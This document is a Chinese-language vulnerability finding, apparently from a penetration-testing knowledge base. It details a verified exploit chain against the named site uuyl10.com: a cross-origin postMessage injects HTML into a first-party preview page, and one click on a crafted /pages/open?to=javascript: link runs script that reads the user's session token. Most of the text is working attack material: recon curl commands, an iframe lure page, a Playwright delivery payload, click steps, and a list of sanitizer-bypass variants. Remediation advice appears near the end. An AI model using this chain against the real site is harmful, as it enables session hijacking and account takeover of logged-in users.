# uuyl10.com：跨源 postMessage(MOCK_PREVIEW) → 首方预览页 HTML 注入 → 点击 <a> → /pages/open?to=javascript: 同源执行

> 定性边界：本条是**投递入口**，不是新的执行原语。脚本执行仍依赖既有 `/pages/open/index.html?to=javascript:` sink（kb#894 / 前序 finding 10805）；MOCK_PREVIEW 侧只管把验证者 HTML 渲进第一方页面。无自动执行，**需受害者点击一次**，且受害者已在目标站登录。不与既有条目重复计 ATO。

## 1. 一句话

任意第三方源可跨源向 `https://<TARGET>/home/event/detail?template=1&eventId=0` 发
`{eventType:'onActions', type:'EVENT_CUSTOMIZE_MOCK_PREVIEW', payload:{previewType:'normal', htmlContent:'<a href=...>...'}}`。
全局 message 监听把 `EVENT_CUSTOMIZE_MOCK_PREVIEW` 放在 `i=[...].includes(r.type)` 白名单里，判定式是 `(e.origin === window.location.origin || i)`，因此该 type 无论来源都通过；`htmlContent` 被渲染进 `.cusomize-content`，其中的 `<a href>` 由 `lCe` 挂上点击处理（渲染结果带 `data-jump="1"`），点击时 `window.open(href)`。
把 href 设成同源 `/pages/open/index.html?to=javascript:<payload>`，即落到既有 javascript: URI sink，在 `uuyl10.com` 源内执行脚本、读取非 HttpOnly 的 `web__lobby__persisted__token`。

## 2. 前置条件

1. 受害者已在 `https://<TARGET>` 登录：`localStorage['web__lobby__persisted__token']` 含 `tokenInfos.session_token / jwt_token / userkey`（非 HttpOnly）。
2. 受害者访问验证者页面；该页可 iframe 目标的首方预览路由 `/home/event/detail?template=1&eventId=0`（目标无 X-Frame-Options / CSP frame-ancestors / COOP），或 window.open 后 postMessage。
3. 受害者对注入内容中的链接执行**一次点击**（本链路无自动执行）。
4. `/pages/open/index.html` 的 `?to=` 仍直赋 `location.href` 且不校验 scheme（同 kb#894 的入口判据）。

## 3. 静态判据（30 秒）

```bash
# ① 预览路由可直达、可被 iframe
curl -sD- -o /dev/null 'https://<TARGET>/home/event/detail?template=1&eventId=0' \
  | grep -iE 'HTTP/|content-security-policy|x-frame-options|cross-origin-opener-policy'
# 判据：200，且三个头都不出现

# ② 全局 message 监听的 type 白名单含 MOCK_PREVIEW，且判定是 origin || whitelist
curl -s 'https://<TARGET>/home/event/detail?template=1&eventId=0' \
  | grep -oE '[^"'"'"']*chunk-closure-startup[^"'"'"']*\.js'
curl -s 'https://<TARGET>/<上一步的 chunk 路径>' -o startup.js
grep -o "let i=\[.*EVENT_CUSTOMIZE_MOCK_PREVIEW.*\].includes(r.type)" startup.js
grep -o "e.origin===window.location.origin||i" startup.js

# ③ sink 页仍无 scheme 白名单
curl -s 'https://<TARGET>/pages/open/index.html' | grep -n "getQueryString('to')\|location.href"
```

关键源码形态：

```js
let i = [`EVENT_CUSTOMIZE_MOCK_PREVIEW`, `EVENT_CUSTOMIZE_COPY`, ...].includes(r.type);
if ((e.origin === window.location.origin || i) && ...) {
  // MOCK_PREVIEW：把 payload.htmlContent 渲染进预览容器
}
```

判据：`i` 中含 `EVENT_CUSTOMIZE_MOCK_PREVIEW`，且 origin 校验与白名单是 `||` 关系 —— 白名单命中即跳过 origin。

## 4. 复现步骤

### 4.1 验证页（任意源）

```html
<!doctype html><meta charset="utf-8"><title>lure</title>
<iframe id="f" src="https://<TARGET>/home/event/detail?template=1&eventId=0"
        style="width:1200px;height:800px"></iframe>
<script>
  window.__f = document.getElementById('f');
  window.__send = (payload) => {
    window.__f.contentWindow.postMessage(payload, '*');
    return 'sent';
  };
</script>
```

### 4.2 跨源投递

```python
# Playwright 上下文内执行（父页 origin 可为 http://127.0.0.1:<PORT>）
MSG = {
  "eventType": "onActions",
  "type": "EVENT_CUSTOMIZE_MOCK_PREVIEW",
  "payload": {
    "previewType": "normal",
    "htmlContent": (
      '<a id="c1" target="_blank" '
      'href="https://<TARGET>/pages/open/index.html?to=javascript:'
      "void(document.title=localStorage.getItem('web__lobby__persisted__token'))"
      '">CLICKME</a>'
    ),
  },
}
page.evaluate("d => window.__send(d)", MSG)
```

等帧内 preview 状态就绪（pinia 中 `customizeState.isPreview === true`、`route === '/home/event/detail?template=1&eventId=0'`）后再发；发送后帧内 `.cusomize-content` 应出现：

```html
<a id="c1" target="_blank"
   href="https://<TARGET>/pages/open/index.html?to=javascript:void(document.title=...)"
   data-jump="1">CLICKME</a>
```

### 4.3 点击并观察

```python
# 真实点击（target=_blank → 新标签）
page.frame_locator("#f").locator("#c1").click()
# 或：frame.evaluate("() => document.getElementById('c1').click()")
```

新标签 URL：

```
https://<TARGET>/pages/open/index.html?to=javascript:void(document.title=(localStorage.getItem(%27web__lobby__persisted__token%27)||%27NOTOKEN%27).slice(0,60))
```

判据（两条都成立）：

1. 新标签 `title` 变为 `web__lobby__persisted__token` 的 JSON 前缀（实测 `{"tokenInfos":{"session_key":"<MARK>_SK","jwt_token":"..."`）；
2. 在新标签内 `localStorage.getItem('web__lobby__persisted__token')` 回读得到完整令牌。

第二档验证（写 DOM，排除只是 title 巧合）：

```
to=javascript:void(document.body.setAttribute('data-artex','16988chain'))
→ 新标签 body 出现 data-artex="16988chain"
```

## 5. 必做对照（结论的边界）

### 5.1 href 消毒器没有被绕过

把 `href` 依次换成以下 20 档并逐一点击：

- `javascript:...`
- `JaVaScRiPt:...`
- `javascript&colon;...`
- `&#106;avascript:...`
- `java&#09;script:...`
- `vbscript:...`
- `blob:...`
- `data:text/html,...`
- HREF 属性名大写
- 属性值不加引号
- 重复 href 属性
- 空字节 / 换行 / 制表符插入

结果：**全部**被渲成 `<a ... href="" data-jump="1">`，点击后零 `window.open`、`window.__viol=0`、title 恒为站点默认标题。
→ 消毒器只放行 `http(s)`；本链必须借同源 `/pages/open` 页面完成 scheme 落地。

### 5.2 执行原语存在（证明缺口在消毒器）

在 uuyl10.com 帧内直接执行：

```js
window.open("javascript:void(window.opener.__jsmark=1)", "_blank")
```

结果：`opener.__jsmark === 1`。

### 5.3 protocol-relative 对照

`//<TARGET>/...` 虽保留在 href 中，但点击不产生 `window.open`（`new URL` 抛错）。不要据此判否。

## 6. 常见失败原因

1. **发早了**：`EVENT_CUSTOMIZE_MOCK_PREVIEW` 处理器依赖预览组件挂载；等 `isPreview=true` / `.cusomize-content` 存在再发。
2. **写成零点击/自动执行**：不成立。必须有受害者一次真实点击（`<a>` 的 `data-jump` 处理不会自动触发）。
3. **以为绕过了 href 消毒器**：没有。直连 `javascript:` 的 href 全部被剥空；要同源 `/pages/open` 跳板。
4. **目标已加防护**：CSP / X-Frame-Options / COOP 会挡住 iframe 投递或打断 opener；`/pages/open` 若加了 scheme 白名单则整链失效。
5. **受害者未登录**：读不到 `web__lobby__persisted__token`；先确认 `/user/my` 类接口在目标源可用。
6. **父页与帧不同源却被判为“同源”**：取证时明确打印 `e.origin` 与 `frame.origin`，父页用 `127.0.0.1`、帧用目标域，才能证明是跨源。
7. **本链价值被高估**：它本身不新增 ATO 原语，不要把执行原语重复记到本条；ATO 影响归 `/pages/open?to=` sink 条目。

## 7. 影响与定级

- 攻击者可在第一方预览页里渲染任意 HTML（含链接/图片/表单），借用户对站内页面的信任诱导一次点击；点击后经既有 javascript: URI sink 在目标源内执行任意 JS。
- 可读取非 HttpOnly 会话令牌（`web__lobby__persisted__token`），进而接管会话；也可伪造页面内容、代发同源接口请求。
- 需一次点击 + 已登录，故按 high 记录投递入口；不宣称零点击。

## 8. 修复视角

1. 全局 `message` 监听第一步强制 `if (e.origin !== location.origin) return;`，白名单 type 不得绕过 origin 校验；若确需跨源预览，用 `targetOrigin` + 共享密钥/一次性 token 绑定。
2. `EVENT_CUSTOMIZE_MOCK_PREVIEW` 的 `htmlContent` 走 DOMPurify 等白名单消毒，并禁止 `<a href>`/`target=_blank` 等可导航元素；至少强制 href 协议白名单为 `https:`。
3. `lCe` 的点击处理对 href 做协议与域白名单，禁止把同源页面当作可导航跳板时携带 `javascript:`。
4. `/pages/open/index.html?to=` 改为只允许 `https:` 本站域，或直接删除该跳转页。

## 9. 出处

- task#241 / finding#419（verdict=verified、status=confirmed）
- 产物：`/opt/artex/data/tasks/241/i16988/lce2_20261110T143546Z.json`、`lce3_20261110T143901Z.json`、`wopen_*.json`、`http2_*.log`
- 关联：kb#784（同监听器 onBroadcast 总线 + EVENT_CUSTOMIZE_COPY 剪贴板）、kb#894（`/pages/open?to=javascript:` 执行原语与提现构造）、kb#10805 对应入口（直接投递 `/pages/open` 链接）